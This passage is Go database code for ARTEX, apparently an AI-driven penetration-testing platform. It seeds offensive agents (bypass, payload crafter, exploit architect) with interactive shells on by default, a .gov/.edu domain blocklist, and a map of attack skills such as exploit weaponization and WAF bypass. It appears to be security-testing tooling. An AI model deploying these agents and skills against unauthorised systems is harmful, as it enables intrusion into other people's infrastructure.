// Package db is the PostgreSQL data source for ARTEX (取代旧 graph 单文件 SQLite)。
// 它打开连接、应用 schema、并 seed 内置 agent 与变量目录。
package db

import (
	"context"
	"database/sql"
	_ "embed"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"
	"unicode/utf8"

	"github.com/Autumn-27/artex/config"
	"github.com/jackc/pgx/v5"
	"github.com/jackc/pgx/v5/pgconn"
	"github.com/jackc/pgx/v5/stdlib" // pgx database/sql driver ("pgx") + stdlib.OpenDB
)

//go:embed schema.sql
var schemaSQL string

const schemaMigrationLockKey int64 = 7337741001

const (
	defaultMaxOpenConns = 32
	defaultQueryLimit   = 200
)

// clipRunes truncates s to at most maxRunes Unicode code points cleanly.
func clipRunes(s string, maxRunes int) string {
	if maxRunes <= 0 {
		return ""
	}
	if utf8.RuneCountInString(s) <= maxRunes {
		return s
	}
	r := []rune(s)
	return string(r[:maxRunes])
}

// resolveQueryLimit resolves a query limit using config.DB.QueryLimitDefault when req <= 0,
// falling back to def, and clamping only when hardMax > 0.
func resolveQueryLimit(req, def, hardMax int) int {
	if req <= 0 {
		if cfgDef := config.Snapshot().Config.DB.QueryLimitDefault; cfgDef > 0 {
			req = cfgDef
		} else {
			req = def
		}
	}
	if req <= 0 {
		req = defaultQueryLimit
	}
	if hardMax > 0 && req > hardMax {
		req = hardMax
	}
	return req
}

var schemaDeadlockRetryDelays = [...]time.Duration{
	100 * time.Millisecond,
	250 * time.Millisecond,
	500 * time.Millisecond,
	time.Second,
}

type schemaExecer interface {
	ExecContext(context.Context, string, ...any) (sql.Result, error)
}

func isPostgresDeadlock(err error) bool {
	var pgErr *pgconn.PgError
	return errors.As(err, &pgErr) && pgErr.Code == "40P01"
}

func applySchemaWithRetry(ctx context.Context, execer schemaExecer, sleep func(time.Duration)) error {
	for attempt := 0; ; attempt++ {
		if _, err := execer.ExecContext(ctx, schemaSQL); err != nil {
			if !isPostgresDeadlock(err) || attempt >= len(schemaDeadlockRetryDelays) {
				return err
			}
			sleep(schemaDeadlockRetryDelays[attempt])
			continue
		}
		return nil
	}
}

// withSchemaMigrationLock pins the session-level lock to one checked-out
// connection. Running pg_advisory_lock through *sql.DB is incorrect because a
// later schema or unlock call may use a different pooled PostgreSQL session.
func withSchemaMigrationLock(ctx context.Context, sqlDB *sql.DB, action func(*sql.Conn) error) (err error) {
	conn, err := sqlDB.Conn(ctx)
	if err != nil {
		return err
	}
	defer conn.Close()
	if _, err := conn.ExecContext(ctx, `SELECT pg_advisory_lock($1)`, schemaMigrationLockKey); err != nil {
		return fmt.Errorf("advisory lock: %w", err)
	}
	defer func() {
		if _, unlockErr := conn.ExecContext(context.Background(), `SELECT pg_advisory_unlock($1)`, schemaMigrationLockKey); unlockErr != nil && err == nil {
			err = fmt.Errorf("advisory unlock: %w", unlockErr)
		}
	}()
	return action(conn)
}

// coordinateWithSchemaMigration makes long, multi-table archive transactions
// mutually exclusive with startup DDL while allowing ordinary runtime queries
// to continue normally.
func coordinateWithSchemaMigration(tx *sql.Tx) error {
	if _, err := tx.Exec(`SELECT pg_advisory_xact_lock($1)`, schemaMigrationLockKey); err != nil {
		return fmt.Errorf("coordinate with schema migration: %w", err)
	}
	return nil
}

// DSN resolves the PostgreSQL connection string and reports where it came from.
// Precedence: env ARTEX_PG_DSN > config file (config.json). There is no
// built-in default — it errors if neither source is configured.
func DSN() (dsn, source string, err error) {
	return config.PostgresDSN()
}

// ResolvePGDSN returns the active PostgreSQL test/runtime DSN checking ARTEX_PG_DSN first,
// falling back to legacy POJUN_PG_DSN and db.DSN() config resolution.
func ResolvePGDSN() string {
	if v := strings.TrimSpace(os.Getenv("ARTEX_PG_DSN")); v != "" {
		return v
	}
	if v := strings.TrimSpace(os.Getenv("POJUN_PG_DSN")); v != "" {
		return v
	}
	dsn, _, _ := DSN()
	return strings.TrimSpace(dsn)
}

// DB wraps the shared *sql.DB. PG handles its own connection pool + concurrency
// (MVCC), so unlike the old SQLite store there is no process-wide write mutex.
type DB struct{ *sql.DB }

// ensureDatabase connects to the postgres system database and creates the target
// database if it does not exist. Supports both postgres:// URLs and libpq key=value DSNs.
func ensureDatabase(dsn string) error {
	cfg, err := pgx.ParseConfig(dsn)
	if err != nil {
		return nil // unparseable DSN — let the normal Open fail with a clear error
	}
	dbName := strings.TrimSpace(cfg.Database)
	if dbName == "" || dbName == "postgres" {
		return nil
	}
	adminCfg := cfg.Copy()
	adminCfg.Database = "postgres"
	admin := stdlib.OpenDB(*adminCfg)
	defer admin.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	if err := admin.PingContext(ctx); err != nil {
		// If the caller lacks privilege on the maintenance postgres DB, let Open try the target directly.
		var pgErr *pgconn.PgError
		if errors.As(err, &pgErr) && pgErr.Code == "42501" {
			return nil
		}
		return fmt.Errorf("connect postgres maintenance db (%s): %w", config.Redact(dsn), err)
	}
	var exists bool
	if err := admin.QueryRowContext(ctx, `SELECT true FROM pg_database WHERE datname=$1`, dbName).Scan(&exists); err != nil && !errors.Is(err, sql.ErrNoRows) {
		return fmt.Errorf("check database %q: %w", dbName, err)
	}
	if !exists {
		if _, err := admin.ExecContext(ctx, `CREATE DATABASE `+pgx.Identifier{dbName}.Sanitize()); err != nil {
			var pgErr *pgconn.PgError
			if errors.As(err, &pgErr) && pgErr.Code == "42P04" {
				return nil
			}
			return fmt.Errorf("create database %q: %w", dbName, err)
		}
	}
	return nil
}

func resolveDBPoolSettings(ctx context.Context, sqlDB *sql.DB) (openConns, idleConns int, maxLife, maxIdle time.Duration) {
	snap := config.Snapshot()
	dbCfg := snap.Config.DB
	cfgOpen := dbCfg.MaxOpenConns
	if cfgOpen <= 0 {
		cfgOpen = snap.Config.Database.MaxOpenConns
	}
	var pgMaxStr string
	qCtx, cancel := context.WithTimeout(ctx, 3*time.Second)
	defer cancel()
	_ = sqlDB.QueryRowContext(qCtx, `SHOW max_connections`).Scan(&pgMaxStr)
	pgMax, _ := strconv.Atoi(strings.TrimSpace(pgMaxStr))

	safeCap := 0
	if pgMax > 0 {
		reserve := pgMax / 5
		if reserve < 8 {
			reserve = 8
		}
		safeCap = pgMax - reserve
		if safeCap < 8 {
			safeCap = pgMax - 1
		}
		if safeCap < 4 {
			safeCap = 4
		}
	}
	if cfgOpen > 0 {
		openConns = cfgOpen
	} else if safeCap > 0 {
		openConns = pgMax / 2
		if openConns < defaultMaxOpenConns {
			openConns = defaultMaxOpenConns
		}
		if openConns > 128 {
			openConns = 128
		}
	} else {
		openConns = defaultMaxOpenConns
	}
	if safeCap > 0 && openConns > safeCap {
		openConns = safeCap
	}
	if dbCfg.MaxIdleConns > 0 {
		idleConns = dbCfg.MaxIdleConns
	} else {
		idleConns = openConns
	}
	if idleConns > openConns {
		idleConns = openConns
	}
	maxLife = 30 * time.Minute
	if dbCfg.ConnMaxLifetimeSec > 0 {
		maxLife = time.Duration(dbCfg.ConnMaxLifetimeSec) * time.Second
	}
	maxIdle = 5 * time.Minute
	if dbCfg.ConnMaxIdleTimeSec > 0 {
		maxIdle = time.Duration(dbCfg.ConnMaxIdleTimeSec) * time.Second
	}
	return openConns, idleConns, maxLife, maxIdle
}

// Open connects, applies the schema (idempotent), and seeds builtin rows.
func Open(dsn string) (*DB, error) {
	if err := ensureDatabase(dsn); err != nil {
		return nil, err
	}
	sqlDB, err := sql.Open("pgx", dsn)
	if err != nil {
		return nil, err
	}
	if err := sqlDB.Ping(); err != nil {
		sqlDB.Close()
		return nil, fmt.Errorf("ping postgres (%s): %w", config.Redact(dsn), err)
	}
	openConns, idleConns, maxLife, maxIdle := resolveDBPoolSettings(context.Background(), sqlDB)
	sqlDB.SetMaxOpenConns(openConns)
	sqlDB.SetMaxIdleConns(idleConns)
	sqlDB.SetConnMaxLifetime(maxLife)
	sqlDB.SetConnMaxIdleTime(maxIdle)
	d := &DB{sqlDB}
	// pgx runs multi-statement Exec via the simple protocol when there are no args.
	// Keep the dedicated lock connection checked out until both DDL and seeding
	// finish so concurrent application instances cannot initialize out of order.
	err = withSchemaMigrationLock(context.Background(), sqlDB, func(conn *sql.Conn) error {
		if err := applySchemaWithRetry(context.Background(), conn, time.Sleep); err != nil {
			return fmt.Errorf("apply schema: %w", err)
		}
		if err := d.seedBuiltins(); err != nil {
			return fmt.Errorf("seed builtins: %w", err)
		}
		return nil
	})
	if err != nil {
		sqlDB.Close()
		return nil, err
	}
	return d, nil
}

// OpenReadOnly opens an existing database without applying schema or seeding
// builtins. Offline reporting tools must not mutate the target deployment.
func OpenReadOnly(dsn string) (*DB, error) {
	sqlDB, err := sql.Open("pgx", dsn)
	if err != nil {
		return nil, err
	}
	sqlDB.SetMaxOpenConns(4)
	sqlDB.SetMaxIdleConns(4)
	sqlDB.SetConnMaxLifetime(30 * time.Minute)
	if err := sqlDB.Ping(); err != nil {
		sqlDB.Close()
		return nil, fmt.Errorf("ping postgres (%s): %w", config.Redact(dsn), err)
	}
	return &DB{sqlDB}, nil
}

// builtinAgent describes one of the fixed agents and its prompt-variable catalog.
type builtinAgent struct {
	key, name, role, desc string
	vars                  []promptVar
	interactiveShell      bool // 建行时的默认交互式 shell 开关；ON CONFLICT 不覆盖用户后续手动开关
	runSeconds            *int // 建行时的单次 run 墙钟上限(秒)；nil=用种子默认(3600)，0=不限时
}

type promptVar struct{ name, desc, example, source string }

// intp 返回 v 的指针，用于给 builtinAgent 可选字段(如 runSeconds)显式取值。
func intp(v int) *int { return &v }

var workerVars = []promptVar{
	{"ProxyAddr", "记录代理地址(驱动 if 双文案)", "127.0.0.1:8080", "runtime"},
	{"WorkerName", "worker 自我标识(可选)", "worker-1", "runtime"},
}

// builtinAgents mirrors docs §5(a). 内置工具不入库；这里只 seed agent + 变量目录。
// 注：planner/worker/mainagent/auto 的交互式 shell 默认由下方 interactive_shell_default_v1
// 块统一置 true（尊重后续 toggle）；这里的 interactiveShell 只给需要「建行即默认开」的新 agent。
var builtinAgents = []builtinAgent{
	{"goals", "目标拆解", "goals", "把渗透任务目标拆解成若干独立、可验证的子目标。", []promptVar{
		{"EngagementDescription", "任务描述（测试对象/背景）", "测试 example.com 站点", "exploration"},
		// Now 是全局 runtime 变量(见 server.globalPromptVars),不再在各 agent 目录里
		// 重复定义,否则 withGlobalVars 追加时会与全局项撞名。
	}, false, intp(0)},
	{"planner", "规划", "planner", "读取态势、判定目标，只在确有未覆盖的新方向时补充探索意图（每任务一个规划循环）。", []promptVar{
		{"Goal", "任务总目标", "拿下 example.com 的管理员权限", "exploration"},
		{"AssetSummary", "资产计数/类型分布摘要(可选)", "domain:3 ip:5 site:2", "distilled"},
	}, true, intp(0)},
	{"mainagent", "主", "main", "人机接口：观察进展，把人的意图落成 hint 或高优先级意图。", []promptVar{
		{"Goal", "当前任务目标", "拿下 example.com 的管理员权限", "exploration"},
		{"AssetSummary", "开局态势摘要(可选)", "domain:3 ip:5", "distilled"},
		{"FindingsSummary", "已确认漏洞摘要(可选)", "high:1 medium:2", "distilled"},
	}, true, intp(0)},
	{"worker", "执行", "worker", "领取一条意图执行，把发现的事实/漏洞写回知识图谱后停止。", workerVars, true, intp(0)},
	{"worker_recon", "侦察专家 (Recon)", "worker", "外部侦察、资产梳理、web_rscan 无害 XSS/DOM-XSS、SPA 爬取与云元数据 SSRF 专家。", workerVars, true, intp(0)},
	{"worker_static_research", "静态审计专家 (Static)", "worker", "全程序 CPG 污点追踪、Tree-Sitter 语义 AST 切片与事务型 VFS 补丁专家。", workerVars, true, intp(0)},
	{"worker_fuzzer", "模糊测试专家 (Fuzzer)", "worker", "多消毒器矩阵编译、JVM Jazzer、结构化语法变异与持续模糊测试专家。", workerVars, true, intp(0)},
	{"worker_debugger_triage", "崩溃调试专家 (Debugger)", "worker", "无头 GDB/LLDB 调试、ASan 栈归一化、符号求解与稳定性校验专家。", workerVars, true, intp(0)},
	{"worker_bypass", "安全边界绕过专家 (Bypass)", "worker", "全平面 WAF/过滤器差分探针、协议解析差异、CSP/网关规范化绕过与 Android Frida/Pinning 突破专家。", workerVars, true, intp(0)},
	{"worker_payload_crafter", "利用载荷锻造专家 (Payload Crafter)", "worker", "上下文精确逃逸载荷合成、多阶段编码链、API/Cloud/Android 实战 PoC 与多跳利用链输入锻造专家。", workerVars, true, intp(0)},
	{"worker_chaining", "漏洞串联专家 (Chaining)", "worker", "Web/API/Cloud/Mobile 多原语漏洞串联升级（P4/P3→P2→P1）与跨平面因果链实证专家。", workerVars, true, intp(0)},
	{"worker_extension", "浏览器扩展安全审计专家 (Extension)", "worker", "Chrome/Chromium MV2/MV3、Microsoft Edge 与 Firefox (.xpi) 扩展解包、Tree-Sitter 污点与多浏览器动态攻击面实证专家。", workerVars, true, intp(0)},
	{"worker_exploit_architect", "武器化架构师 (Exploit)", "worker", "ROP/Z3/angr/堆风水利用链编排、单包并发竞态与确定性 PoV 交付专家。", workerVars, true, intp(0)},
	// Auto:内置「平台操作」agent。不参与渗透编排循环,经对话页驱动,用工具操作平台。
	{"auto", "Auto", "assistant", "平台操作助手：用工具管理任务(建/看/暂停/给提示)与资产，并可创建/修改 skill、自定义工具、MCP。", nil, true, intp(0)},
	// 渗透测试:内置「独立渗透」agent。经对话页驱动,一人从侦察到收尾走完整条渗透链,自己规划自己执行自己验证。默认开启交互式 shell。
	{"pentest", "渗透测试", "assistant", "独立渗透 agent：一人从侦察→找攻击面→深入利用→验证→收尾走完整条链，自己规划、自己执行、自己对抗式验证。", nil, true, intp(0)},
	// 规划纠偏：任务绑定会话，只读态势 + 调整优先级/暂停恢复/纠偏终止，不创建意图（规划者是唯一意图写者）。
	{"planreview", "规划纠偏", "assistant", "任务级规划纠偏：读态势、调优先级、暂停/恢复待领意图、给运行中意图纠偏或终止，并把新方向作为提案交给规划者。", nil, false, intp(0)},
	// AI 环境修复：宿主环境页一键触发，读体检、批量安装缺失工具、读进度并汇报失败原因。
	{"hostfix", "环境修复", "assistant", "宿主环境修复助手：读体检结果、批量安装缺失工具、确认安装结果并解释失败原因。", nil, false, intp(0)},
}

// seedBuiltins inserts the fixed built-in agents and their variable catalog (idempotent).
func (d *DB) seedBuiltins() error {
	for _, a := range builtinAgents {
		var agentID int64
		err := d.QueryRow(`
INSERT INTO agents(key, name, description, role, builtin, enabled, interactive_shell, run_seconds)
VALUES ($1, $2, NULLIF($3,''), $4, true, true, $5, COALESCE($6, 0))
ON CONFLICT (key) DO UPDATE SET name = EXCLUDED.name, description = EXCLUDED.description
RETURNING id`, a.key, a.name, a.desc, a.role, a.interactiveShell, a.runSeconds).Scan(&agentID)
		if err != nil {
			return fmt.Errorf("agent %s: %w", a.key, err)
		}
		for _, v := range a.vars {
			if _, err := d.Exec(`
INSERT INTO agent_prompt_vars(agent_id, var_name, description, example, source)
VALUES ($1, $2, $3, $4, $5)
ON CONFLICT (agent_id, var_name) DO UPDATE
  SET description = EXCLUDED.description, example = EXCLUDED.example, source = EXCLUDED.source`,
				agentID, v.name, v.desc, v.example, v.source); err != nil {
				return fmt.Errorf("agent %s var %s: %w", a.key, v.name, err)
			}
		}
	}
	// Drop catalog entries for variables that were renamed, so the white-list no
	// longer advertises a name templates can't resolve (EngagementTitle→Description).
	// 'Now' 从各 agent 目录提升为全局 runtime 变量后,旧库里 goals 仍残留一条 'Now'
	// 会与全局项撞名(前端变量列表 key 重复);一并清掉。
	if _, err := d.Exec(`DELETE FROM agent_prompt_vars WHERE var_name IN ('EngagementTitle', 'CoverageGaps', 'Now')`); err != nil {
		return fmt.Errorf("cleanup renamed vars: %w", err)
	}
	// Default-on interactive_shell for the runtime agents (planner/worker/mainagent/auto)
	// ONCE — respects a later user toggle-off (guarded by a settings flag). goals(one-shot
	// decomposer) stays off. Runs after the column exists (schema applied before seed).
	if v, _, _ := d.GetSetting("interactive_shell_default_v1"); v != "true" {
		if _, err := d.Exec(`UPDATE agents SET interactive_shell=true WHERE key IN ('planner','worker','mainagent','auto')`); err != nil {
			return fmt.Errorf("seed interactive_shell defaults: %w", err)
		}
		_ = d.SetSetting("interactive_shell_default_v1", "true")
	}
	// Seed the built-in browser (Playwright) MCP once — DISABLED by default (用户
	// 需要时自行启用), no proxy by default. The traffic-capture toggle injects/strips
	// the recording proxy + CA at runtime (server.Manager.syncBrowserMCPProxy).
	// Insert only if absent so we never clobber user edits (args/env/enabled/
	// visibility) on restart.
	if _, err := d.Exec(`
INSERT INTO mcp_servers(name, transport, command, args, env, enabled)
VALUES ('browser', 'stdio', 'npx', $1, '{}', false)
ON CONFLICT (name) DO NOTHING`,
		`["@playwright/mcp","--headless"]`); err != nil {
		return fmt.Errorf("seed browser mcp: %w", err)
	}
	// Seed PortSwigger Burp Suite Pro MCP bridge cleanly under 'burp-bridge' so the
	// Web UI Official Burp MCP SSE preset can own name='burp' without UNIQUE collision.
	// Migrate untouched legacy default seed rows ('burp' -> 'burp-bridge') safely.
	if _, err := d.Exec(`
UPDATE mcp_servers SET name='burp-bridge'
WHERE name='burp' AND transport='stdio' AND command='python'
  AND args::text='["skills/web-hunter/scripts/burp_mcp_server.py"]'
  AND NOT EXISTS (SELECT 1 FROM mcp_servers WHERE name='burp-bridge')`); err != nil {
		return fmt.Errorf("migrate legacy burp seed: %w", err)
	}
	if _, err := d.Exec(`
INSERT INTO mcp_servers(name, transport, command, args, env, enabled)
VALUES ('burp-bridge', 'stdio', 'python', $1, '{}', false)
ON CONFLICT (name) DO NOTHING`,
		`["skills/web-hunter/scripts/burp_mcp_server.py"]`); err != nil {
		return fmt.Errorf("seed burp-bridge mcp: %w", err)
	}
	// NOTE: the placeholder ScopeSentry data-source MCP (empty URL + empty X-API-Key,
	// disabled) is seeded directly in schema.sql §F so a raw `psql < schema.sql` init
	// also gets it. schema.sql is Exec'd on every startup, so it stays idempotent.
	if err := d.seedBuiltinSkillVisibility(); err != nil {
		return fmt.Errorf("seed skill visibility: %w", err)
	}
	if err := d.seedBuiltinTaskPlaybooks(); err != nil {
		return fmt.Errorf("seed task playbooks: %w", err)
	}
	if err := d.seedBuiltinTaskPlaybooksV2(); err != nil {
		return fmt.Errorf("seed task playbooks v2: %w", err)
	}
	if err := d.seedBuiltinTaskPlaybooksV4(); err != nil {
		return fmt.Errorf("seed task playbooks v4: %w", err)
	}
	if err := d.seedDefaultInterceptRules(); err != nil {
		return fmt.Errorf("seed intercept rules: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV2(); err != nil {
		return fmt.Errorf("seed intercept rules v2: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV3(); err != nil {
		return fmt.Errorf("seed intercept rules v3: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV4(); err != nil {
		return fmt.Errorf("seed intercept rules v4: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV5(); err != nil {
		return fmt.Errorf("seed intercept rules v5: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV6(); err != nil {
		return fmt.Errorf("seed intercept rules v6: %w", err)
	}
	if err := d.seedDefaultInterceptRulesV7(); err != nil {
		return fmt.Errorf("seed intercept rules v7: %w", err)
	}
	if err := d.migrateListenerRuleTimeout(); err != nil {
		return fmt.Errorf("migrate listener rule timeout: %w", err)
	}
	if err := d.migrateBuiltinRulePatterns(); err != nil {
		return fmt.Errorf("migrate builtin rule patterns: %w", err)
	}
	if err := d.migrateBuiltinRuleActions(); err != nil {
		return fmt.Errorf("migrate builtin rule actions: %w", err)
	}
	if err := d.migrateJudgeTimeoutSeconds(); err != nil {
		return fmt.Errorf("migrate judge timeout: %w", err)
	}
	if err := d.migrateBuiltinJudgeRuleTimeout180(); err != nil {
		return fmt.Errorf("migrate builtin judge rule timeout: %w", err)
	}
	if err := d.migrateTargetPoCInterceptRules(); err != nil {
		return fmt.Errorf("migrate target poc intercept rules: %w", err)
	}
	if err := d.migrateV4HoneypotOverlapRules(); err != nil {
		return fmt.Errorf("migrate v4 honeypot overlap rules: %w", err)
	}
	if err := d.migrateAgentRunSeconds(); err != nil {
		return fmt.Errorf("migrate agent run seconds: %w", err)
	}
	if err := d.migrateIntentBudgetTokens(); err != nil {
		return fmt.Errorf("migrate intent budget tokens: %w", err)
	}
	if err := d.seedDefaultAssetInterceptRules(); err != nil {
		return fmt.Errorf("seed asset intercept rules: %w", err)
	}
	return nil
}

// seedDefaultAssetInterceptRules inserts the built-in asset blocklist (fuzzy
// domain matches for government / education sites) once on first startup. Gated
// by a settings flag so a user's later disable/delete is never resurrected on
// restart — same policy as the intercept-rule seed.
func (d *DB) seedDefaultAssetInterceptRules() error {
	snap := config.Snapshot()
	if snap.SkipDefaultDomainBlocks || snap.Config.Guard.SkipDefaultDomainBlocks {
		return nil
	}
	if v, _, _ := d.GetSetting("asset_intercept_default_rules_v1"); v == "done" {
		return nil
	}
	rules := []struct {
		kind    string
		pattern string
		note    string
	}{
		{"fuzzy_domain", ".gov", "[内置] 政府网站 (.gov)"},
		{"fuzzy_domain", ".gov.cn", "[内置] 政府网站 (.gov.cn)"},
		{"fuzzy_domain", ".edu", "[内置] 教育网站 (.edu)"},
		{"fuzzy_domain", ".edu.cn", "[内置] 教育网站 (.edu.cn)"},
	}
	for _, r := range rules {
		if _, err := d.Exec(`
INSERT INTO asset_intercept_rules(enabled, kind, pattern, note, builtin)
VALUES (true, $1, $2, $3, true)
ON CONFLICT DO NOTHING`, r.kind, r.pattern, r.note); err != nil {
			return fmt.Errorf("asset rule %q: %w", r.pattern, err)
		}
	}
	return d.SetSetting("asset_intercept_default_rules_v1", "done")
}

// builtinSkillVisibility maps a shipped skill's directory name → the built-in
// agent keys that should see it by default. The skill FILES themselves live on the
// filesystem (SkillDir, loaded by norma at runtime); DB only carries this visibility
// binding. Skills omitted here (e.g. playwright-cli, scopesentry) ship invisible by
// default — the user turns them on per-agent when needed. scopesentry additionally
// declares `mcps: ScopeSentry`, which only takes effect once it's made visible and
// that MCP is enabled/configured.
var builtinSkillVisibility = map[string][]string{
	// Web & API reconnaissance / active exploitation
	"api-recon":            {"auto", "pentest", "worker", "worker_recon", "worker_exploit_architect"},
	"api-security-testing": {"auto", "pentest", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_exploit_architect"},
	"api-fuzz-brain":       {"worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect"},
	"attack-surface-recon": {"auto", "pentest", "worker", "worker_recon", "worker_bypass"},
	"web-hunter":           {"auto", "pentest", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	"web-attack-methods":   {"auto", "pentest", "worker", "worker_recon", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	"cloud-attack-methods": {"auto", "pentest", "worker", "worker_recon", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect"},
	"cairn-ooda-hunting":   {"auto", "pentest", "worker", "worker_recon", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	"hexstrike-bridge":     {"planner", "auto", "pentest", "worker", "worker_recon", "worker_static_research", "worker_fuzzer", "worker_debugger_triage", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	// Static research, CPG taint, source auditing & remediation
	"source-code-hunting":  {"auto", "pentest", "worker", "worker_static_research", "worker_exploit_architect"},
	"src-hunting":          {"auto", "pentest", "worker", "worker_static_research"},
	"src-acceptance":       {"auto", "pentest", "worker", "worker_static_research", "worker_exploit_architect", "reporter"},
	"cpg-taint":            {"auto", "pentest", "worker", "worker_static_research", "worker_debugger_triage", "worker_payload_crafter", "worker_extension", "worker_exploit_architect"},
	"patch-watch":          {"planner", "auto", "pentest", "retester", "mainagent", "worker", "worker_recon", "worker_static_research", "worker_fuzzer", "worker_debugger_triage", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect", "reporter"},
	"vuln-hunting":         {"planner", "auto", "pentest", "worker", "worker_static_research", "worker_recon", "worker_exploit_architect"},
	"playwright-cli":       {"pentest", "worker", "worker_recon", "worker_bypass"},
	"threat-modeling":      {"auto", "pentest", "worker", "worker_static_research"},
	"component-vuln-intel": {"auto", "pentest", "worker", "worker_recon", "worker_static_research", "reporter"},
	"remediation":          {"pentest", "worker", "worker_static_research", "worker_payload_crafter", "worker_exploit_architect"},
	// Build, fuzzing, debugging & exploit weaponization
	"build-engine":                {"pentest", "worker", "worker_static_research", "worker_fuzzer"},
	"fuzz-brain":                  {"planner", "pentest", "worker", "worker_fuzzer", "worker_debugger_triage", "worker_chaining", "worker_exploit_architect"},
	"debugger":                    {"pentest", "worker", "worker_fuzzer", "worker_debugger_triage"},
	"forge":                       {"pentest", "worker", "worker_debugger_triage", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect"},
	"exploit-agent-weaponization": {"pentest", "worker", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect"},
	"zero-day-research":           {"pentest", "worker", "worker_static_research", "worker_fuzzer", "worker_debugger_triage", "worker_payload_crafter", "worker_exploit_architect"},
	// Specialized ecosystems
	"active-directory-attack":  {"planner", "pentest", "worker", "worker_recon", "worker_bypass", "worker_chaining", "worker_exploit_architect"},
	"ai-llm-app-attack":        {"pentest", "worker", "worker_recon", "worker_exploit_architect"},
	"apk-reverse":              {"pentest", "worker", "worker_static_research", "worker_debugger_triage", "worker_bypass", "worker_payload_crafter", "worker_chaining"},
	"binary-mobile-reversing":  {"pentest", "worker", "worker_static_research", "worker_debugger_triage", "worker_bypass"},
	"mini-program":             {"pentest", "worker", "worker_recon", "worker_fuzzer", "worker_bypass"},
	"smart-contract-audit":     {"worker", "worker_static_research", "worker_exploit_architect"},
	"wireless-hardware-attack": {"pentest", "worker"},
	"redteam-ops":              {"pentest", "worker", "worker_exploit_architect"},
	"redteam-opsec":            {"planner", "pentest", "worker", "worker_recon", "worker_bypass", "worker_chaining", "worker_exploit_architect"},
	// Verification & output standards
	"pentest-verification":     {"auto", "pentest", "retester", "worker", "worker_recon", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect", "reporter"},
	"pentest-output-standards": {"auto", "pentest", "worker", "reporter"},
	"reporting":                {"auto", "pentest", "worker", "worker_exploit_architect", "reporter"},
	// Extended tactical / enterprise / fraud / REA skills (from Pojun)
	"blackgray-hunting":           {"planner", "pentest", "worker", "mainagent", "worker_recon", "worker_chaining", "worker_exploit_architect", "reporter"},
	"business-fraud-testing":      {"planner", "pentest", "worker", "mainagent", "worker_recon", "worker_fuzzer", "worker_chaining", "worker_exploit_architect", "reporter"},
	"payment-security":            {"planner", "pentest", "worker", "worker_recon", "worker_fuzzer", "worker_chaining", "worker_exploit_architect", "reporter"},
	"java-middleware-hunting":     {"planner", "pentest", "worker", "worker_recon", "worker_static_research", "worker_fuzzer", "worker_bypass", "worker_exploit_architect"},
	"cloud-k8s-hunting":           {"planner", "pentest", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_chaining", "worker_exploit_architect", "reporter"},
	"network-service-enumeration": {"planner", "pentest", "worker", "worker_recon"},
	"cn-oa-hunting":               {"planner", "pentest", "worker", "worker_recon", "worker_exploit_architect"},
	"rea-binary-reversing":        {"pentest", "worker", "worker_static_research", "worker_debugger_triage", "worker_exploit_architect"},
	"rea-app-behavior-analysis":   {"planner", "pentest", "worker", "worker_recon", "worker_static_research"},
	"rea-vuln-verification":       {"pentest", "worker", "worker_recon", "worker_debugger_triage", "worker_bypass", "worker_chaining", "worker_exploit_architect"},
	// Deep P1-P6 offensive research, PATT corpus, protocol & MASTG skills
	"payloads-all-the-things":           {"planner", "auto", "pentest", "retester", "mainagent", "worker", "worker_recon", "worker_static_research", "worker_fuzzer", "worker_debugger_triage", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	"payload-craft-and-waf-bypass":      {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect", "reporter"},
	"web-advanced-protocols-and-client": {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect"},
	"browser-extension-audit":           {"planner", "auto", "pentest", "retester", "mainagent", "worker", "worker_recon", "worker_static_research", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect", "reporter"},
	"code-variant-and-diff-audit":       {"planner", "auto", "pentest", "retester", "worker", "worker_static_research", "worker_debugger_triage", "worker_payload_crafter", "worker_extension", "worker_exploit_architect", "reporter"},
	"api-protocols-and-auth-abuse":      {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_fuzzer", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_extension", "worker_exploit_architect", "reporter"},
	"cloud-iam-cicd-and-saas-attack":    {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_static_research", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect", "reporter"},
	"k8s-rbac-and-runtime-escape":       {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_static_research", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect", "reporter"},
	"android-mastg-deep-audit":          {"planner", "auto", "pentest", "retester", "worker", "worker_recon", "worker_static_research", "worker_fuzzer", "worker_debugger_triage", "worker_bypass", "worker_payload_crafter", "worker_chaining", "worker_exploit_architect", "reporter"},
